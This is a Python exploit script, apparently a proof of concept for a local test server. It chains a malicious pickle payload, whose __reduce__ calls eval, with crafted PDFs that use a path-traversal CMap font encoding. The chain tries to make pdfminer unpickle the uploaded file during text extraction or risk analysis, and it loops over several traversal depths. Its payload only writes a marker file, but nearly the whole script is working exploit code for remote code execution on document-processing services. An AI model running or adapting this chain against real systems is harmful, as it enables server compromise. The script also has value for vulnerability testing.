#!/usr/bin/env python3
import sys
import os
import gzip
import pickle
import struct
import time
import urllib.request
import urllib.error
import json
import io

BENIGN = "--benign" in sys.argv
BASE = "http://127.0.0.1:8000"

def wait_for_server():
    for _ in range(30):
        try:
            req = urllib.request.Request(f"{BASE}/health")
            resp = urllib.request.urlopen(req, timeout=2)
            return
        except Exception:
            time.sleep(0.5)
    raise RuntimeError("Server not ready")

def upload_file(filename, data, content_type="application/octet-stream"):
    boundary = b"----FormBoundary7MA4YWxkTrZu0gW"
    body = b""
    body += b"--" + boundary + b"\r\n"
    body += f'Content-Disposition: form-data; name="file"; filename="{filename}"\r\n'.encode()
    body += f'Content-Type: {content_type}\r\n'.encode()
    body += b"\r\n"
    body += data
    body += b"\r\n"
    body += b"--" + boundary + b"--\r\n"
    
    req = urllib.request.Request(
        f"{BASE}/documents",
        data=body,
        headers={"Content-Type": f"multipart/form-data; boundary={boundary.decode()}"},
        method="POST"
    )
    resp = urllib.request.urlopen(req, timeout=10)
    return resp.read()

def make_malicious_pickle():
    """Create a pickle that creates a file in /tmp/vexds_watch/ when deserialized."""
    import pickle as _pickle
    
    class Exploit:
        def __reduce__(self):
            # Create a file in /tmp/vexds_watch/
            return (eval, ("__import__('builtins').open('/tmp/vexds_watch/pwned','w').close() or {}",))
    
    payload = _pickle.dumps(Exploit(), protocol=2)
    return gzip.compress(payload)

def make_minimal_pdf_benign():
    """Create a minimal valid PDF for benign mode."""
    pdf = b"%PDF-1.4\n"
    pdf += b"1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n"
    pdf += b"2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n"
    pdf += b"3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>\nendobj\n"
    xref_pos = len(pdf)
    pdf += b"xref\n0 4\n"
    pdf += b"0000000000 65535 f \n"
    pdf += b"0000000009 00000 n \n"
    pdf += b"0000000058 00000 n \n"
    pdf += b"0000000115 00000 n \n"
    pdf += b"trailer\n<< /Size 4 /Root 1 0 R >>\n"
    pdf += b"startxref\n"
    pdf += str(xref_pos).encode() + b"\n"
    pdf += b"%%EOF\n"
    return pdf

def make_malicious_pdf(pickle_filename):
    """Create a PDF that references a CMap name with path traversal to our pickle file.
    
    The CMap name needs to resolve so that when _load_data appends '.pickle.gz',
    it finds our uploaded file. The file is in pdfs/ directory.
    pdfminer's cmap directory is something like site-packages/pdfminer/cmap/
    We need path traversal from there to the CWD/pdfs/ directory.
    
    The _load_data function also checks CMAP_PATH env var first (default /usr/share/pdfminer/).
    
    We'll use enough ../ to get to root, then go to the absolute path of the working directory.
    """
    # The pickle filename without .pickle.gz suffix
    # pickle_filename is like "evil.pickle.gz", so name should resolve to path to "evil"
    # _load_data does: filename = "%s.pickle.gz" % name
    # Then checks os.path.join(directory, filename) for each directory
    # 
    # We can set CMAP_PATH... no we can't, it's server-side.
    # The cmap_paths are:
    #   1. os.environ.get("CMAP_PATH", "/usr/share/pdfminer/")
    #   2. os.path.join(os.path.dirname(__file__), "cmap")  # pdfminer's cmap dir
    #
    # For path traversal from /usr/share/pdfminer/:
    #   name = "../../../proc/self/cwd/pdfs/evil"
    #   filename = "../../../proc/self/cwd/pdfs/evil.pickle.gz"
    #   path = /usr/share/pdfminer/../../../proc/self/cwd/pdfs/evil.pickle.gz
    #        = /proc/self/cwd/pdfs/evil.pickle.gz
    # /proc/self/cwd points to the current working directory of the process
    
    # The pickle file name (without .pickle.gz)
    pickle_base = pickle_filename.replace(".pickle.gz", "")
    
    # Path traversal from /usr/share/pdfminer/ to /proc/self/cwd/pdfs/
    cmap_name = "../../../proc/self/cwd/pdfs/" + pickle_base
    
    # Now build a PDF that uses this as a CMap encoding name
    # We need a font that references this CMap
    # The CMap is referenced via /Encoding in a Type0 font
    
    objects = []
    
    # Object 1: Catalog
    objects.append(b"<< /Type /Catalog /Pages 2 0 R >>")
    
    # Object 2: Pages
    objects.append(b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>")
    
    # Object 3: Page with content and font resource
    objects.append(b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>")
    
    # Object 4: Content stream - use the font to trigger CMap loading
    content = b"BT /F1 12 Tf (Hello) Tj ET"
    objects.append(b"<< /Length " + str(len(content)).encode() + b" >>\nstream\n" + content + b"\nendstream")
    
    # Object 5: Type0 Font referencing our malicious CMap
    cmap_name_bytes = cmap_name.encode('ascii')
    objects.append(b"<< /Type /Font /Subtype /Type0 /BaseFont /MalFont /Encoding /" + cmap_name_bytes + b" /DescendantFonts [6 0 R] >>")
    
    # Object 6: CIDFont descendant  
    objects.append(b"<< /Type /Font /Subtype /CIDFontType2 /BaseFont /MalFont /CIDSystemInfo << /Registry (Adobe) /Ordering (Identity) /Supplement 0 >> >>")
    
    # Build PDF
    pdf = b"%PDF-1.4\n"
    offsets = []
    for i, obj in enumerate(objects):
        offsets.append(len(pdf))
        pdf += f"{i+1} 0 obj\n".encode()
        pdf += obj
        pdf += b"\nendobj\n"
    
    xref_pos = len(pdf)
    pdf += b"xref\n"
    pdf += f"0 {len(objects)+1}\n".encode()
    pdf += b"0000000000 65535 f \n"
    for off in offsets:
        pdf += f"{off:010d} 00000 n \n".encode()
    
    pdf += b"trailer\n"
    pdf += f"<< /Size {len(objects)+1} /Root 1 0 R >>\n".encode()
    pdf += b"startxref\n"
    pdf += str(xref_pos).encode() + b"\n"
    pdf += b"%%EOF\n"
    
    return pdf


def make_malicious_pdf_v2(pickle_filename):
    """Create a PDF where the CMap encoding is specified as a Name object
    that triggers _load_data with path traversal.
    
    In pdfminer, when processing a Type0 font, the /Encoding value is used
    to look up a CMap. If it's a name (not a stream), it calls CMapDB.get_cmap(name)
    which calls _load_data(name).
    """
    pickle_base = pickle_filename.replace(".pickle.gz", "")
    
    # Try multiple traversal depths
    # From /usr/share/pdfminer/ -> need ../../../ to get to /
    # Then /proc/self/cwd/pdfs/{pickle_base}
    cmap_name = "../../../proc/self/cwd/pdfs/" + pickle_base
    
    # PDF names can't have spaces or special chars easily, but / in names
    # needs to be encoded as #2F in PDF name encoding
    # Actually in PDF, a Name token starting with / uses #XX encoding for special chars
    # The / separators in paths would be literal / which PDF would interpret as nested names
    # We need to use #2F for the path separators within the name
    
    # Actually, let's reconsider. In PDF, a Name object is /SomeName
    # Characters like / need to be encoded as #2F within the name
    # So our CMap name "../../../proc/self/cwd/pdfs/evil" becomes:
    # /..#2F..#2F..#2Fproc#2Fself#2Fcwd#2Fpdfs#2Fevil
    
    def encode_pdf_name(s):
        """Encode a string as a PDF Name, encoding special characters."""
        result = b"/"
        for ch in s:
            if ch == '/':
                result += b"#2F"
            elif ch == ' ':
                result += b"#20"
            elif ch == '(':
                result += b"#28"
            elif ch == ')':
                result += b"#29"
            elif ch == '#':
                result += b"#23"
            elif ord(ch) < 33 or ord(ch) > 126:
                result += f"#{ord(ch):02X}".encode()
            else:
                result += ch.encode()
        return result
    
    encoded_name = encode_pdf_name(cmap_name)
    
    objects = []
    
    # Object 1: Catalog
    objects.append(b"<< /Type /Catalog /Pages 2 0 R >>")
    
    # Object 2: Pages
    objects.append(b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>")
    
    # Object 3: Page
    objects.append(b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>")
    
    # Object 4: Content stream
    content = b"BT /F1 12 Tf (Hello) Tj ET"
    objects.append(b"<< /Length " + str(len(content)).encode() + b" >>\nstream\n" + content + b"\nendstream")
    
    # Object 5: Type0 Font
    font_dict = b"<< /Type /Font /Subtype /Type0 /BaseFont /MaliciousFont /Encoding " + encoded_name + b" /DescendantFonts [6 0 R] >>"
    objects.append(font_dict)
    
    # Object 6: CIDFont
    objects.append(b"<< /Type /Font /Subtype /CIDFontType2 /BaseFont /MaliciousFont /CIDSystemInfo << /Registry (Adobe) /Ordering (Identity) /Supplement 0 >> >>")
    
    # Build PDF
    pdf = b"%PDF-1.4\n"
    offsets = []
    for i, obj in enumerate(objects):
        offsets.append(len(pdf))
        pdf += f"{i+1} 0 obj\n".encode()
        pdf += obj
        pdf += b"\nendobj\n"
    
    xref_pos = len(pdf)
    pdf += b"xref\n"
    pdf += f"0 {len(objects)+1}\n".encode()
    pdf += b"0000000000 65535 f \n"
    for off in offsets:
        pdf += f"{off:010d} 00000 n \n".encode()
    
    pdf += b"trailer\n"
    pdf += f"<< /Size {len(objects)+1} /Root 1 0 R >>\n".encode()
    pdf += b"startxref\n"
    pdf += str(xref_pos).encode() + b"\n"
    pdf += b"%%EOF\n"
    
    return pdf


def run_risk_analysis(doc_id):
    payload = json.dumps({"documentId": doc_id}).encode()
    req = urllib.request.Request(
        f"{BASE}/risk-analysis",
        data=payload,
        headers={"Content-Type": "application/json"},
        method="POST"
    )
    try:
        resp = urllib.request.urlopen(req, timeout=15)
        return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()
    except Exception as e:
        return 0, str(e)


def main():
    wait_for_server()
    
    if BENIGN:
        # Just do a normal risk analysis on existing document
        payload = json.dumps({"documentId": "doc-001"}).encode()
        req = urllib.request.Request(
            f"{BASE}/risk-analysis",
            data=payload,
            headers={"Content-Type": "application/json"},
            method="POST"
        )
        try:
            resp = urllib.request.urlopen(req, timeout=10)
            body = resp.read().decode()
            print(f"{resp.status} {body[:200]}")
        except urllib.error.HTTPError as e:
            body = e.read().decode()
            print(f"{e.code} {body[:200]}")
        return
    
    # Step 1: Create malicious pickle payload
    pickle_data = make_malicious_pickle()
    pickle_filename = "exploit.pickle.gz"
    
    # Step 2: Upload the pickle file as if it were a PDF (it gets saved to pdfs/ directory)
    # The app saves uploaded files to PDFS_DIR / file.filename
    print("[*] Uploading malicious pickle file...")
    try:
        resp_data = upload_file(pickle_filename, pickle_data)
        print(f"[*] Pickle upload response: {resp_data[:200]}")
    except Exception as e:
        print(f"[!] Pickle upload error: {e}")
    
    # Step 3: Create and upload the malicious PDF
    print("[*] Creating malicious PDF...")
    pdf_data = make_malicious_pdf_v2(pickle_filename)
    
    print("[*] Uploading malicious PDF...")
    try:
        resp_data = upload_file("malicious.pdf", pdf_data, "application/pdf")
        resp_json = json.loads(resp_data)
        doc_id = resp_json.get("document", {}).get("id", "")
        print(f"[*] PDF upload response, doc_id={doc_id}")
    except Exception as e:
        print(f"[!] PDF upload error: {e}")
        doc_id = ""
    
    # Step 4: The PDF text extraction happens during upload via index_pdf -> PDFPlumberLoader
    # But PDFPlumberLoader uses pdfplumber, not pdfminer directly for text extraction.
    # The extract_pdf_text in api_server.py also uses pdfplumber.
    # However, index_pdf -> PDFPlumberLoader also goes through pdfminer internally
    # (pdfplumber is built on pdfminer).
    # 
    # Let's also try triggering risk analysis which calls extract_pdf_text
    if doc_id:
        print("[*] Triggering risk analysis...")
        status, body = run_risk_analysis(doc_id)
        print(f"[*] Risk analysis: {status} {body[:200]}")
    
    # Also try uploading the PDF directly and let the processing happen
    # The key insight: pdfplumber uses pdfminer under the hood, so when it
    # processes a page with the malicious font, pdfminer's CMapDB._load_data
    # will be called with our path-traversal CMap name.
    
    # Let's also try with PDFMinerLoader which uses pdfminer directly
    # But the app only uses pdfplumber for extraction. However, pdfplumber
    # internally uses pdfminer's PDFPageInterpreter.process_page - which is our sink!
    
    # Wait a moment and check
    time.sleep(1)
    
    # Try another approach: use a CMap name that traverses from pdfminer's cmap dir
    # Find pdfminer's location
    # pdfminer is installed, its cmap dir would be like:
    # /usr/lib/python3.x/site-packages/pdfminer/cmap/
    # From there, we need to traverse to /proc/self/cwd/pdfs/
    # That's: ../../../../proc/self/cwd/pdfs/exploit
    
    # Let's try multiple depths
    for depth in range(3, 12):
        traversal = "../" * depth + "proc/self/cwd/pdfs/exploit"
        print(f"[*] Trying depth {depth}: {traversal}")
        pdf_data = make_malicious_pdf_v2_custom(pickle_filename, traversal)
        try:
            resp_data = upload_file(f"mal_{depth}.pdf", pdf_data, "application/pdf")
            resp_json = json.loads(resp_data)
            did = resp_json.get("document", {}).get("id", "")
            if did:
                status, body = run_risk_analysis(did)
                print(f"    Risk analysis: {status}")
        except Exception as e:
            print(f"    Error: {e}")
    
    # Also try absolute path traversal 
    # The _load_data checks /usr/share/pdfminer/ first
    # os.path.join("/usr/share/pdfminer/", "../../../tmp/something.pickle.gz")
    # = "/usr/share/pdfminer/../../../tmp/something.pickle.gz" = "/tmp/something.pickle.gz"
    # But we need the pickle to already be at that location.
    # Actually, we uploaded the pickle to pdfs/ which is the CWD/pdfs/
    # So we need to get from the cmap_paths base to CWD/pdfs/
    
    print("[*] Done.")


def make_malicious_pdf_v2_custom(pickle_filename, cmap_name):
    """Create a PDF with custom CMap path traversal name."""
    pickle_base = pickle_filename.replace(".pickle.gz", "")
    
    def encode_pdf_name(s):
        result = b"/"
        for ch in s:
            if ch == '/':
                result += b"#2F"
            elif ch == ' ':
                result += b"#20"
            elif ch == '#':
                result += b"#23"
            elif ord(ch) < 33 or ord(ch) > 126:
                result += f"#{ord(ch):02X}".encode()
            else:
                result += ch.encode()
        return result
    
    encoded_name = encode_pdf_name(cmap_name)
    
    objects = []
    objects.append(b"<< /Type /Catalog /Pages 2 0 R >>")
    objects.append(b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>")
    objects.append(b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>")
    
    content = b"BT /F1 12 Tf (Hello) Tj ET"
    objects.append(b"<< /Length " + str(len(content)).encode() + b" >>\nstream\n" + content + b"\nendstream")
    
    font_dict = b"<< /Type /Font /Subtype /Type0 /BaseFont /MalFont /Encoding " + encoded_name + b" /DescendantFonts [6 0 R] >>"
    objects.append(font_dict)
    
    objects.append(b"<< /Type /Font /Subtype /CIDFontType2 /BaseFont /MalFont /CIDSystemInfo << /Registry (Adobe) /Ordering (Identity) /Supplement 0 >> >>")
    
    pdf = b"%PDF-1.4\n"
    offsets = []
    for i, obj in enumerate(objects):
        offsets.append(len(pdf))
        pdf += f"{i+1} 0 obj\n".encode()
        pdf += obj
        pdf += b"\nendobj\n"
    
    xref_pos = len(pdf)
    pdf += b"xref\n"
    pdf += f"0 {len(objects)+1}\n".encode()
    pdf += b"0000000000 65535 f \n"
    for off in offsets:
        pdf += f"{off:010d} 00000 n \n".encode()
    
    pdf += b"trailer\n"
    pdf += f"<< /Size {len(objects)+1} /Root 1 0 R >>\n".encode()
    pdf += b"startxref\n"
    pdf += str(xref_pos).encode() + b"\n"
    pdf += b"%%EOF\n"
    
    return pdf


if __name__ == "__main__":
    main()
